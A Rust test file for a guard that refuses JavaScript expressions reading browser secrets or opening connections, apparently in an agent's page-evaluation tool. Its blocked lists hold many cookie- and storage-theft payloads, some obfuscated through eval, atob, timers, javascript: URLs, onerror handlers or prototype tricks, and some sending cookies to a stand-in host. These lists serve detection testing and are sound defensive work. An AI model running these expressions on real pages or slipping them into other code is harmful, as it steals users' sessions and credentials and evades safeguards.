//! Wave 19: container flow through array methods and iteration, and linear-time analysis of deeply
//! nested delimiters. Every case here is mirrored in packages/secret-redaction/test/evaluateGuard.test.ts.

use super::is_blocked_cookie_evaluate_expression as blocked;
use super::tokenizer::{guard_work, reset_guard_work};

const CONTAINER_FLOW_BLOCKED: &[&str] = &[
    "[document].at(0).cookie",
    "[document].pop().cookie",
    "[document].shift().cookie",
    "[document].slice(0, 1)[0].cookie",
    "[document].slice(0,1)[0].cookie",
    "[document].find(Boolean).cookie",
    "[document].filter(Boolean).at(-1).cookie",
    "[document].reverse()[0].cookie",
    "[document].concat([]).pop().cookie",
    "[document].values().next().value.cookie",
    "for (const x of [document]) x.cookie",
    "for (let x of [document]) { x.cookie }",
    "for (const [x] of [[document]]) x.cookie",
    "for (const w of [window]) w.localStorage.getItem('t')",
    "[document].map(x => x.cookie)",
    "[document].map((x) => x.cookie)",
    "[document].forEach(function (x) { x.cookie })",
    "[document].reduce((acc, d) => d.cookie, '')",
    "[window].map((w) => w.localStorage)",
    "const arr = [document]; const [x] = arr; x.cookie",
    "const arr = [document]; arr.slice(0, 1)[0].cookie",
    "const arr = [document]; for (const x of arr) x.cookie",
    "const arr = [document]; arr.find(Boolean).cookie",
    "const arr = [document]; arr.map((d) => d.cookie)",
    "const a = [window]; const [w] = a; w.localStorage",
    "[...[document]][0].cookie",
    "const arr = [...[document]]; arr.pop().cookie",
    "Array.from([document]).pop().cookie",
    "Array.of(document).at(0).cookie",
    "new Set([document]).forEach((d) => d.cookie)",
    "const { 0: d } = [document]; d.cookie",
    "[navigator].at(0).credentials.get({ password: true })",
    "[performance].pop().getEntries()",
    "[document].map(x=>x)[0].cookie",
    "[document].flatMap(x=>[x])[0].cookie",
    "[document].reduce((a,x)=>x).cookie",
    "[document].reduceRight((a, x) => x, null).cookie",
    "[window].map((w) => w)[0].localStorage",
    "const arr = [document]; arr.map((d) => d).pop().cookie",
];

const CONTAINER_FLOW_ALLOWED: &[&str] = &[
    "[document].map((d) => d.title)",
    "for (const d of [document]) d.title",
    "[document].at(0).title",
    "[1, 2, 3].map((x) => x * 2)",
    "[document.title].map((t) => t.length)",
    "for (const el of document.querySelectorAll('li')) el.textContent",
    "document.querySelectorAll('a').forEach((a) => a.href)",
    "let nodes = [document]; for (const root of nodes) { root.querySelectorAll('li') } nodes = nodes.filter((el) => el && el.nodeType === 1); const [only] = nodes; only.textContent",
    "let nodes = [document]; nodes = nodes.slice(i, i + 1); const [only] = nodes; only.querySelectorAll('a').length",
];

#[test]
fn container_flow_through_array_methods_and_iteration_is_blocked() {
    let missed: Vec<&str> = CONTAINER_FLOW_BLOCKED
        .iter()
        .copied()
        .filter(|expr| !blocked(expr))
        .collect();
    assert!(missed.is_empty(), "not blocked: {missed:#?}");
}

#[test]
fn benign_container_and_iteration_use_stays_allowed() {
    let refused: Vec<&str> = CONTAINER_FLOW_ALLOWED
        .iter()
        .copied()
        .filter(|expr| blocked(expr))
        .collect();
    assert!(refused.is_empty(), "wrongly blocked: {refused:#?}");
}

fn nested(open: &str, inner: &str, close: &str, depth: usize) -> String {
    let mut out = String::with_capacity((open.len() + close.len()) * depth + inner.len());
    for _ in 0..depth {
        out.push_str(open);
    }
    out.push_str(inner);
    for _ in 0..depth {
        out.push_str(close);
    }
    out
}

/// Deeply nested input must be analyzed in about linear time. Before Wave 19 every opener rescanned
/// its whole group (and classification unwrapped every remaining level again), so 8000 nested
/// parentheses took tens of seconds. The bound is two orders of magnitude above the linear cost.
/// Classifications nested deeper than `MAX_HOST_NESTING` (arrays in arrays, groups in groups,
/// getPrototypeOf of getPrototypeOf) are refused instead of recursing without bound.
#[test]
fn deeply_nested_delimiters_are_analyzed_without_quadratic_rescans() {
    let depth = 8_000;
    let shapes: Vec<(&str, String, bool)> = vec![
        (
            "parens around document",
            nested("(", "document", ")", depth) + ".cookie",
            true,
        ),
        ("parens around a name", nested("(", "x", ")", depth), false),
        ("brackets", nested("[", "x", "]", depth), true),
        ("braces", nested("{", "x", "}", depth), false),
        ("calls", nested("f(", "x", ")", depth), false),
        (
            "arrow params",
            "const g = ".to_string() + &nested("(a) => (", "a", ")", depth),
            false,
        ),
        (
            "getPrototypeOf",
            nested("Object.getPrototypeOf(", "x", ")", depth / 4),
            true,
        ),
        (
            "Reflect.get",
            nested("Reflect.get(", "x", ", 'title')", depth / 4),
            false,
        ),
        ("call groups", nested("(", "x", ")(y)", depth), true),
        ("with", nested("with (", "o", ") {}", depth / 2), false),
        (
            "returns",
            "const h = ".to_string() + &nested("() => { return ", "1", " }", depth / 2),
            false,
        ),
        (
            "array literals with methods",
            nested("[", "x", "].at(0)", depth / 2),
            true,
        ),
        (
            "brackets within the nesting bound",
            nested("[", "x", "]", 32),
            false,
        ),
        (
            "getPrototypeOf within the nesting bound",
            nested("Object.getPrototypeOf(", "x", ")", 32),
            false,
        ),
        (
            "document within the nesting bound",
            nested("[", "document", "]", 32) + ".length",
            false,
        ),
        (
            "document within the nesting bound, read",
            nested("[", "document", "]", 32) + "[0]",
            true,
        ),
    ];
    for (name, expr, expect_blocked) in shapes {
        reset_guard_work();
        let verdict = blocked(&expr);
        let work = guard_work();
        assert_eq!(verdict, expect_blocked, "{name}");
        assert!(
            work.total() <= expr.len().saturating_mul(20).saturating_add(8192),
            "{name}: {} chars spent super-linear work {work:?}",
            expr.len()
        );
    }
}

/// P15-1 probe (2026-12-12): reads the alias analysis could not see. A member named `cookie` on a
/// value it cannot classify, code run from a value or a string, and a getter looked up by name.
/// Mirrored in packages/secret-redaction/test/evaluateGuard.test.ts.
const P15_BLOCKED: &[&str] = &[
    "this.cookie",
    "this.document.cookie",
    "opener.document.cookie",
    "function f(){return this.cookie}; f.call(document)",
    "(function(){ return arguments[0].cookie })(document)",
    "const o = {d: document}; o['d']['cookie']",
    "o.d?.['cookie']",
    "(0, eval)('document.cookie')",
    "(0, eval)(atob('ZG9jdW1lbnQuY29va2ll'))",
    "window['ev'+'al']('document.cookie')",
    "window['ev'+'al'](atob('ZG9jdW1lbnQuY29va2ll'))",
    "new (document.defaultView.Function)('return document.cookie')()",
    "Reflect.construct(Function, ['return document.cookie'])()",
    "import('data:text/javascript,export default document.cookie')",
    "import('https://example.com/x.js')",
    "setTimeout('fetch(\"//x?\"+document.cookie)')",
    "setTimeout(atob('ZmV0Y2goZG9jdW1lbnQuY29va2llKQ=='))",
    "window.setInterval(`navigator.sendBeacon('//x', document.cookie)`, 9)",
    "Document.prototype.__lookupGetter__.call(document, 'cookie').call(document)",
    "location.href = 'javascript:fetch(\"//x?\"+document.cookie)'",
    "a.href = 'javascript:localStorage.getItem(\"t\")'",
];

const P15_ALLOWED: &[&str] = &[
    "document.querySelector('.banner .cookie').click()",
    "document.querySelector('.cookie-banner button')?.click()",
    "document.body.innerText.includes('No caches found')",
    "document.title.includes('localStorage quota')",
    "x instanceof Function",
    "typeof f === 'function' && Function.prototype.toString.call(f).includes('native')",
    "new Promise((r) => setTimeout(r, 500))",
    "setTimeout(() => document.title, 10)",
    "setTimeout(function () { return 1 }, 10)",
    "({ eval: 1, Function: 2 })",
    "const cookieBanner = document.getElementById('cookie-consent'); Boolean(cookieBanner)",
    "[...document.querySelectorAll('a')].map((a) => a.href).filter((h) => h.includes('evaluate'))",
];

#[test]
fn reads_the_alias_analysis_cannot_see_are_blocked() {
    let missed: Vec<&str> = P15_BLOCKED
        .iter()
        .copied()
        .filter(|expr| !blocked(expr))
        .collect();
    assert!(missed.is_empty(), "not blocked: {missed:#?}");
}

#[test]
fn prose_selectors_and_timers_with_functions_stay_allowed() {
    let refused: Vec<&str> = P15_ALLOWED
        .iter()
        .copied()
        .filter(|expr| blocked(expr))
        .collect();
    assert!(refused.is_empty(), "wrongly blocked: {refused:#?}");
}

/// P15-1 review round 1: every blocked store, not only `cookie`, on a value the analysis cannot
/// classify (`this` and `opener` are windows), and timers used as values or given text.
/// Mirrored in packages/secret-redaction/test/evaluateGuard.test.ts.
const P15_R1_BLOCKED: &[&str] = &[
    "this.localStorage.getItem('t')",
    "this.sessionStorage",
    "this.indexedDB.databases()",
    "this.caches.keys()",
    "this.cookieStore.getAll()",
    "this.navigator.credentials.get({})",
    "this.performance.getEntries()",
    "opener.localStorage",
    "opener.cookieStore.getAll()",
    "(function(){return arguments[0].localStorage})(window)",
    "const o = {d: window}; o['d']['localStorage']",
    "const o = {d: window}; o.d.localStorage.getItem('t')",
    "arguments[0].navigator.credentials.get({})",
    "x.y.performance.getEntriesByType('resource')",
    "const n = this.navigator; n.credentials.get({})",
    "let cfg = {}; cfg = window; cfg.localStorage",
    "const cfg = {}; (function (cfg) { return cfg.localStorage })(window)",
    "setTimeout((atob('ZG9jdW1lbnQuY29va2ll')))",
    "(0, setTimeout)(atob('ZG9jdW1lbnQuY29va2ll'))",
    "const t = setTimeout; t(atob('ZG9jdW1lbnQuY29va2ll'))",
    "const code = atob('ZG9jdW1lbnQuY29va2ll'); setTimeout(code, 1)",
    "setTimeout(this.code, 1)",
    "Reflect.apply(setInterval, window, [atob('eA==')])",
    "location.href = 'javascript:' + atob('ZmV0Y2goZG9jdW1lbnQuY29va2llKQ==')",
];

const P15_R1_ALLOWED: &[&str] = &[
    "const cfg = { localStorage: false, caches: [] }; cfg.localStorage || cfg.caches.length",
    "const prefs = { cookie: 'accepted' }; prefs.cookie",
    "window.navigator.userAgent",
    "this.document.title",
    "this.location.href",
    "new Promise((resolve) => setTimeout(resolve, 300))",
    "new Promise(r => setTimeout(r, 300))",
    "function tick() { return 1 } setTimeout(tick, 10)",
    "setTimeout(async () => { document.title }, 5)",
    "document.querySelector('a[href^=\"javascript:\"]')",
    "typeof setTimeout",
];

#[test]
fn every_store_on_an_unclassified_value_and_timers_running_text_are_blocked() {
    let missed: Vec<&str> = P15_R1_BLOCKED
        .iter()
        .copied()
        .filter(|expr| !blocked(expr))
        .collect();
    assert!(missed.is_empty(), "not blocked: {missed:#?}");
    let refused: Vec<&str> = P15_R1_ALLOWED
        .iter()
        .copied()
        .filter(|expr| blocked(expr))
        .collect();
    assert!(refused.is_empty(), "wrongly blocked: {refused:#?}");
}

/// P15-1 review round 2: a const object that takes a window as its prototype, spreads or holds one is
/// not plain; a const bound once to a function literal is a timer callback.
/// Mirrored in packages/secret-redaction/test/evaluateGuard.test.ts.
const P15_R2_BLOCKED: &[&str] = &[
    "const box = { __proto__: this }; box.cookie",
    "const box = { __proto__: window }; box.localStorage.getItem('t')",
    "const box = {}; box.__proto__ = window; box.localStorage",
    "const box = {}; Object.setPrototypeOf(box, window); box.localStorage",
    "const box = { ...window }; box.localStorage.getItem('t')",
    "const box = { w: window }; box.localStorage",
    "const cb = atob('ZG9jdW1lbnQuY29va2ll'); setTimeout(cb, 10)",
    "const cb = () => 1; cb = 'document.cookie'; setTimeout(cb, 10)",
];

const P15_R2_ALLOWED: &[&str] = &[
    "const cb = () => document.title; setTimeout(cb, 10)",
    "const tick = function () { return 1 }; setInterval(tick, 50)",
    "const run = async () => { await 1 }; setTimeout(run, 0)",
    "const cfg = { localStorage: false, caches: [], n: 1, s: 'x', o: { a: null } }; cfg.localStorage",
];

#[test]
fn prototype_tricks_are_not_plain_and_named_function_callbacks_stay_allowed() {
    let missed: Vec<&str> = P15_R2_BLOCKED
        .iter()
        .copied()
        .filter(|expr| !blocked(expr))
        .collect();
    let refused: Vec<&str> = P15_R2_ALLOWED
        .iter()
        .copied()
        .filter(|expr| blocked(expr))
        .collect();
    assert!(
        missed.is_empty() && refused.is_empty(),
        "not blocked: {missed:#?}\nwrongly blocked: {refused:#?}"
    );
}

/// P15-1 Opus review: the tokenizer reads JS as V8 does (Unicode spaces, U+2028/U+2029 line ends,
/// HTML-like comments, regular expression literals, an ambiguous `/` that would hide text), every
/// string is judged as code, destructuring reads a store like a member, a shadowed timer callback
/// is not one, and `PerformanceObserver` and obfuscated `javascript:` URLs are refused.
/// Mirrored in packages/secret-redaction/test/evaluateGuard.test.ts.
const P15_R3_BLOCKED: &[&str] = &[
    "// x\u{2028}document.cookie",
    "// x\u{2029}document.cookie",
    "document\u{00A0}.cookie",
    "document\u{FEFF}.cookie",
    "window\u{00A0}.localStorage.getItem('t')",
    "/[/*]/; x = document.cookie; /[*/]/; x",
    "/'/; x = document[\"coo\"+\"kie\"]; //'",
    "x = 1 <!-- '\ndocument[\"coo\"+\"kie\"] //'",
    "x = 1\n--> '\ndocument[\"coo\"+\"kie\"] //'",
    "if (1) /'/; x = arguments[0].cookie; //'",
    "(({cookie}) => cookie)(document)",
    "function f({cookie}){return cookie}; f(document)",
    "const [{cookie}] = [document]",
    "const {d: {cookie}} = {d: document}",
    "for (const {cookie} of [document]) cookie",
    "try { throw document } catch ({cookie}) { cookie }",
    "const {cookie} = document.body.ownerDocument",
    "const {['coo'+'kie']: c} = document.body.ownerDocument",
    "(({localStorage: s}) => s.getItem('t'))(window)",
    "const f = () => 1; (function (f) { setTimeout(f, 0) })(atob('ZG9jdW1lbnQuY29va2ll'))",
    "new Promise((r) => { [atob('eA==')].forEach((r) => setTimeout(r)) })",
    "new PerformanceObserver((l) => l.getEntries()).observe({type: 'resource', buffered: true})",
    "location.href = 'java\\x09script:' + atob('eA==')",
    "location.href = '\\x01javascript:' + atob('eA==')",
    "document.body.innerHTML = '<img src=x onerror=\"x=document[\\'coo\\'+\\'kie\\']\">'",
];

const P15_R3_ALLOWED: &[&str] = &[
    "/[a-z]+/.test(document.title)",
    "document.title.replace(/\\s+/g, ' ')",
    "const re = /'/; re.test(document.title)",
    "const a = 4, b = 2; a / b",
    "(1 + 2) / 3",
    "const h = {}; request('/api', { credentials: 'include', headers: h })",
    "const prefs = { cookie: 'accepted' }; prefs.cookie",
    "// note: reads the title\ndocument.title",
    "document.title // the title",
    "new Promise((resolve) => setTimeout(resolve, 300))",
];

#[test]
fn the_guard_reads_js_as_v8_does_and_destructuring_reads_like_a_member() {
    let missed: Vec<&str> = P15_R3_BLOCKED
        .iter()
        .copied()
        .filter(|expr| !blocked(expr))
        .collect();
    let refused: Vec<&str> = P15_R3_ALLOWED
        .iter()
        .copied()
        .filter(|expr| blocked(expr))
        .collect();
    assert!(
        missed.is_empty() && refused.is_empty(),
        "not blocked: {missed:#?}\nwrongly blocked: {refused:#?}"
    );
}

/// P15-1 Opus review round 2: a regular expression the tokenizer takes is checked as code too (V8
/// may read division there: after `x++`, `of`, `await`, `yield`, a non-ASCII name, `1.` or another
/// regular expression); `extends` starts an operand; braces join the hidden text; only a `)` that
/// closes an `if` / `while` / `for` / `with` head is ambiguous. Mirrored in evaluateGuard.test.ts.
const P15_R4_BLOCKED: &[&str] = &[
    "x = 0; x++ /(c = document.cookie)/ 1; c",
    "x = 0; x-- /(c = document.cookie)/ 1; c",
    "/a/ /(c = document.cookie)/ 1; c",
    "var of = 1; of /(c = document.cookie)/ 1; c",
    "var await = 1; await /(c = document.cookie)/ 1; c",
    "var yield = 1; yield /(c = document.cookie)/ 1; c",
    "var \u{e9} = 1; \u{e9} /(c = document.cookie)/ 1; c",
    "1./(c = document.cookie)/1; c",
    "class A extends /'/.constructor {}; c = document.body.getRootNode().cookie //'",
    "\u{60}${(() => { if (1) /{/; return 0 })()}\u{60} + document.body.getRootNode().cookie + \u{60}\u{60}",
    // A comment between a postfix `++` and the `/`; `℘` is a name to V8.
    "x = 0; x++ /* c */ /(c = document.cookie)/ 1; c",
    "var \u{2118} = 1; \u{2118} /(c = document.cookie)/ 1; c",
    // Read as a division, `/a|/` makes the next `/` open a regular expression that runs to `/x/`.
    "var x = 1; if (x) /a|/; c = document.cookie; /x/; c",
    // Read as a division, `<!--` would start a comment.
    "var x = 1; if (x) /<!--/; c = document.cookie; c",
    "for await (const x of []) /'/; c = document.body.getRootNode().cookie //'",
];

const P15_R4_ALLOWED: &[&str] = &[
    "const page = Math.ceil((120) / 20); location.href = '/search?page=' + page",
    "\u{60}${(w) / 2}px\u{60} + ' ' + \u{60}${(h) / 2}px\u{60}",
    "const avg = (a + b) / 2; console.log('avg: ' + avg + ' / ' + n)",
    "let cookie = null; if (x) { cookie = 'present' }",
    "if (ok) /done/.test(document.title)",
    "const n = 1.5 / 3; n",
    "s.replace(/[/'\"]/g, '')",
    "/^https?:\\/\\//.test(location.href)",
    "for (const m of /\\d+/g.exec(s) || []) n += m",
    "const total = count++ / pages; total",
    "function f() { cookie = 1 } f()",
    "try { cookie = read() } finally { done = true }",
];

#[test]
fn regex_bodies_are_checked_as_code_and_only_control_heads_are_ambiguous() {
    let missed: Vec<&str> = P15_R4_BLOCKED
        .iter()
        .copied()
        .filter(|expr| !blocked(expr))
        .collect();
    let refused: Vec<&str> = P15_R4_ALLOWED
        .iter()
        .copied()
        .filter(|expr| blocked(expr))
        .collect();
    assert!(
        missed.is_empty() && refused.is_empty(),
        "not blocked: {missed:#?}\nwrongly blocked: {refused:#?}"
    );
}

/// An unterminated regular expression scan is bounded: a long line of `/[` does linear work; so
/// do regular expressions inside character classes and strings, whose bodies are read again.
#[test]
fn repeated_unterminated_regex_scans_stay_linear() {
    for (unit, small_n, full_n) in [
        ("/[", 2_048usize, 32_768usize),
        (")/[", 1_365, 21_845),
        ("/a[/]b[/]c/;", 341, 5_461),
        ("'/[\"/[/]/\"]/'+", 292, 4_681),
    ] {
        let measure = |n: usize| {
            let expr = unit.repeat(n);
            reset_guard_work();
            let _ = blocked(&expr);
            (expr.len(), guard_work())
        };
        let (len_n, work_n) = measure(small_n);
        let (len_4n, work_4n) = measure(small_n * 4);
        assert!(
            work_4n.total() <= work_n.total() * 5 + 16_384,
            "unit {unit:?} grew super-linearly: 1x({len_n})={work_n:?}, 4x({len_4n})={work_4n:?}"
        );
        let (len_full, work_full) = measure(full_n);
        assert!(
            work_full.regex_scan_steps <= len_full.saturating_mul(24).saturating_add(16_384),
            "unit {unit:?} ({len_full} chars) exceeded linear regex scan budget: {work_full:?}"
        );
        assert!(
            work_full.tokenize_chars <= len_full.saturating_mul(6).saturating_add(1024),
            "unit {unit:?} ({len_full} chars) re-tokenized super-linearly: {work_full:?}"
        );
    }
}

const HOST_ACCESS_BLOCKED: &[&str] = &[
    // Connections, by name, member, constant key, alias and pattern.
    "fetch('/api')",
    "const h = {}; fetch('/api', { credentials: 'include', headers: h })",
    "window.fetch('/api')",
    "self['fet' + 'ch']('/api')",
    "frame.contentWindow?.fetch('/api')",
    "(0, fetch)('/api')",
    "const f = fetch; f('/api')",
    "const { fetch: f } = window; f('/api')",
    "const { 'fetch': f } = window; f('/api')",
    "const { ['fetch']: f } = window; f('/api')",
    "(({ fetch }) => fetch('/api'))(window)",
    "ok ? fetch : null",
    "Reflect.get(window, 'fetch')('/api')",
    "new XMLHttpRequest().open('GET', '/api')",
    "new window.XMLHttpRequest()",
    "navigator.sendBeacon('/api', document.title)",
    "navigator['sendBeacon']('/api')",
    "new WebSocket('wss://a.example')",
    "new EventSource('/events')",
    // Host objects under another name.
    "new Proxy(window, {})",
    "Object.create(document)",
    "Object.create(window).name",
    "Object['create'](document)",
    "const make = Object.create; make(document)",
    "Object.create(proto)",
    // Enumeration.
    "Object.entries(window)",
    "Object.values(document)",
    "Object.getOwnPropertyNames(globalThis)",
    "Reflect.ownKeys(window)",
    "Reflect['ownKeys'](document)",
    "Object.entries(navigator)",
    "const w = window; Object.values(w)",
    "Object.entries(...[window])",
    "Object.assign({}, window)",
    "JSON.stringify({ ...window })",
    "({ a: 1, ...document })",
    "[window].map(Object.values)",
    "Object.entries.call(Object, window)",
    "const O = Object; O.entries(window)",
    "const { entries: e } = Object; e(window)",
    "const { entries } = Object; entries(window)",
    "(o => o.entries(self))(Object)",
    "({}).constructor.entries(window)",
    "Object.entries(document.defaultView)",
    "Object.entries(window ?? {})",
    "Object.entries(window || {})",
    "Object.entries(true ? window : 0)",
    "Object.entries(Object(window))",
    "Object.entries(document.querySelector('iframe').contentWindow)",
    "Object.entries(frame.contentWindow)",
    "const m = 'entries'; Object[m](window)",
    "const m = 'entries'; ({}).constructor[m](window)",
    "const w = window ?? self; Object.values(w)",
    "const c = ok ? 0 : window; const d = c || {}; Object.assign({}, d)",
    "const o = { __proto__: window }; o['fe'.concat('tch')]('/api')",
    "o['__proto__'] = window; o.x",
    "let w; w ??= window; Object.entries(w)",
    "for (const w of [window ?? {}]) Object.entries(w)",
    // An everyday name is still a window when nothing declares it, or when it is declared from one.
    "Object.entries(top)",
    "Object.entries(parent ?? {})",
    "const { top } = window; Object.entries(top)",
    "const self = window; const top = self; Object.entries(top)",
    "const parent = frame.contentWindow; Object.assign({}, parent)",
    "{ const top = 1 } Object.entries(top)",
    "((top) => Object.entries(top))(window)",
    "const f = (top) => Object.entries(top); f(self)",
    "[window].map((parent) => Object.values(parent))",
    // Every spelling of a name.
    r"window['f\etch']('/api')",
    r"window['\146etch']('/api')",
    "window['fe\\\ntch']('/api')",
    "window['fe\\\r\ntch']('/api')",
    r"document.createElement('\script')",
    r"document.createElement('\163cript')",
    r"document.createElement('\u{73}cript')",
    r"document['\cookie']",
    r"window['l\ocalStorage'].getItem('t')",
    // Script elements.
    "document.createElement('script')",
    "document.createElement('SCRIPT')",
    "document.createElement(`scr${'ipt'}`)",
    "document['createElement']('script')",
    "document.createElement(tag)",
    "const make = document.createElement.bind(document); make('script')",
    "const { createElement: c } = document; c('script')",
    "document.createElementNS('http://www.w3.org/1999/xhtml', 'script')",
    "document.createElementNS('http://www.w3.org/2000/svg', 'svg:script')",
];

const HOST_ACCESS_ALLOWED: &[&str] = &[
    "Object.entries(window.__STATE__)",
    "Object.values(document.querySelectorAll('a')).length",
    "Object.entries({ title: document.title })",
    "Object.getOwnPropertyNames(config)",
    "Object.assign({}, document.body.dataset)",
    "({ ...document.body.dataset })",
    "[...document.querySelectorAll('a')].map((a) => a.href)",
    "Object.keys(items).map((k) => items[k])",
    "[...document.querySelectorAll('li')].entries().next().value",
    "new FormData(document.forms[0]).entries()",
    "Object.create(null)",
    "document.createElement('div').tagName",
    "document.createElementNS('http://www.w3.org/2000/svg', 'svg').tagName",
    "const cfg = { fetch: true, method: 'GET' }; cfg.fetch",
    "document.body.innerText.includes('fetch(')",
    "document.querySelector('#script-fetch')?.textContent",
    "['fetch', 'WebSocket'].length",
    "x instanceof Object && document.title",
    "document.body.innerText.match(/fetch/i)",
    "/Proxy|WebSocket/.test(document.title)",
    "const re = /XMLHttpRequest/; re.test(document.title)",
    "Object.entries({ window: innerWidth, parent: 1 })",
    "Object.entries(typeof window === 'undefined' ? {} : config)",
    "const top = window === parent; Object.entries({ a: 1 })",
    "const a = { b: 1 }; Object.entries(a); document.title",
    "const n = Object.keys(data).length; const d = document; d.title",
    "document.title && /fetch/.test(document.title)",
    "const t = document.title; /fetch/.test(t)",
    "(() => { return /WebSocket/.test(document.title) })()",
    "Object.entries([...document.querySelectorAll('td')].reduce((acc, el) => { const top = Math.round(el.getBoundingClientRect().top); (acc[top] ??= []).push(el.textContent); return acc; }, {}))",
    "const {top, left} = el.getBoundingClientRect(); Object.assign({href: el.href}, {top, left})",
    "const {top, left} = el.getBoundingClientRect(); Object.entries({top, left})",
    "const {top, left} = el.getBoundingClientRect(); ({...{top, left}})",
    "const r = el.getBoundingClientRect(), top = r.top; Object.entries({top})",
    "Object.entries(rects.map(({ top, left }) => ({ top, left })))",
    "for (const { parent } of rows) Object.values({ parent })",
    "const inFrame = window !== window.top; Object.entries({inFrame})",
    "const stats = countIn(document); Object.entries(stats)",
    r"document.querySelector('a\\.b')?.textContent",
    r"'line\n' + document.title",
    "performance.now()",
];

/// Code that opens connections, wraps, inherits or enumerates a host object, or adds a script element is
/// refused; reads of a value a host object holds, plain data and text that names an API are not.
#[test]
fn network_enumeration_and_script_elements_are_refused() {
    let missed: Vec<&str> = HOST_ACCESS_BLOCKED
        .iter()
        .copied()
        .filter(|expr| !blocked(expr))
        .collect();
    let refused: Vec<&str> = HOST_ACCESS_ALLOWED
        .iter()
        .copied()
        .filter(|expr| blocked(expr))
        .collect();
    assert!(
        missed.is_empty() && refused.is_empty(),
        "not blocked: {missed:#?}\nwrongly blocked: {refused:#?}"
    );
}

/// Following names, scopes and operands stays linear on hostile input, whether or not its groups close:
/// four times the length costs about four times the work, never sixteen.
#[test]
fn host_object_analysis_does_not_rescan_nested_groups() {
    for (open, close) in [
        ("(a=(b=", ""),
        ("f(a=", ""),
        ("[a=", "]"),
        ("const top=(", ")"),
        ("(top=>{", "})"),
        ("__proto__:a?", ""),
        ("of+", ""),
        ("for(w of a)+", ""),
        ("Object.entries(", ")"),
    ] {
        let work = |n: usize| {
            let expr = format!("{}1{}", open.repeat(n), close.repeat(n));
            super::host_access::reset_range_steps();
            let _ = blocked(&expr);
            super::host_access::range_steps()
        };
        let (small, large) = (work(500), work(2_000));
        assert!(
            large <= small * 5 + 4_096,
            "{open:?}: {small} steps grew to {large}"
        );
    }
}

/// Wave 3: a worker, a service worker or a peer connection runs or reaches out beyond the guarded page.
/// Mirrored in packages/secret-redaction/test/evaluateGuard.test.ts case for case.
const BACKGROUND_CONTEXT_BLOCKED: &[&str] = &[
    "new Worker(URL.createObjectURL(new Blob([atob('ZmV0Y2goIi8iKQ==')])))",
    "new Worker('/w.js')",
    "window[\"Worker\"]",
    "new window['Wor' + 'ker']('/w.js')",
    "new (frame.contentWindow?.Worker)('/w.js')",
    "const W = Worker; new W('/w.js')",
    "const { Worker } = window; new Worker('/w.js')",
    "const { Worker: W } = window; new W('/w.js')",
    "Reflect.construct(Worker, ['/w.js'])",
    "Reflect.get(window, 'Worker')",
    "new SharedWorker('/w.js')",
    "window['SharedWorker']",
    "navigator.serviceWorker",
    "navigator.serviceWorker.register('/sw.js')",
    "navigator?.serviceWorker?.controller?.postMessage('x')",
    "navigator['serviceWorker'].ready",
    "const { serviceWorker: s } = navigator; s.register('/sw.js')",
    "Object.getOwnPropertyDescriptor(Navigator.prototype, 'serviceWorker').get.call(navigator)",
    "Navigator.prototype.__lookupGetter__('serviceWorker').call(navigator)",
    "new RTCPeerConnection()",
    "new RTCPeerConnection({ iceServers: [{ urls: 'stun:a.example' }] })",
    "new webkitRTCPeerConnection()",
    "window['RTCPeerConnection']",
    "Reflect.get(window, 'RTCPeerConnection')",
    "new WebTransport('https://a.example')",
    "self['Web' + 'Transport']",
    "Reflect.get(window, 'WebTransport')",
];

const BACKGROUND_CONTEXT_ALLOWED: &[&str] = &[
    "document.body.innerText.includes('Worker')",
    "document.querySelector('.service-worker')?.textContent",
    "['Worker', 'RTCPeerConnection'].length",
    "'serviceWorker' in navigator",
    "JSON.stringify({ Worker: 'Jane', WebTransport: false })",
    "const row = { Worker: 'Jane' }; row.Worker",
    "/SharedWorker|WebTransport/.test(document.title)",
    "document.querySelectorAll('[data-worker]').length",
];

#[test]
fn workers_service_workers_peer_connections_and_webtransport_are_refused() {
    let missed: Vec<&str> = BACKGROUND_CONTEXT_BLOCKED
        .iter()
        .copied()
        .filter(|expr| !blocked(expr))
        .collect();
    let refused: Vec<&str> = BACKGROUND_CONTEXT_ALLOWED
        .iter()
        .copied()
        .filter(|expr| blocked(expr))
        .collect();
    assert!(
        missed.is_empty() && refused.is_empty(),
        "not blocked: {missed:#?}\nwrongly blocked: {refused:#?}"
    );
}
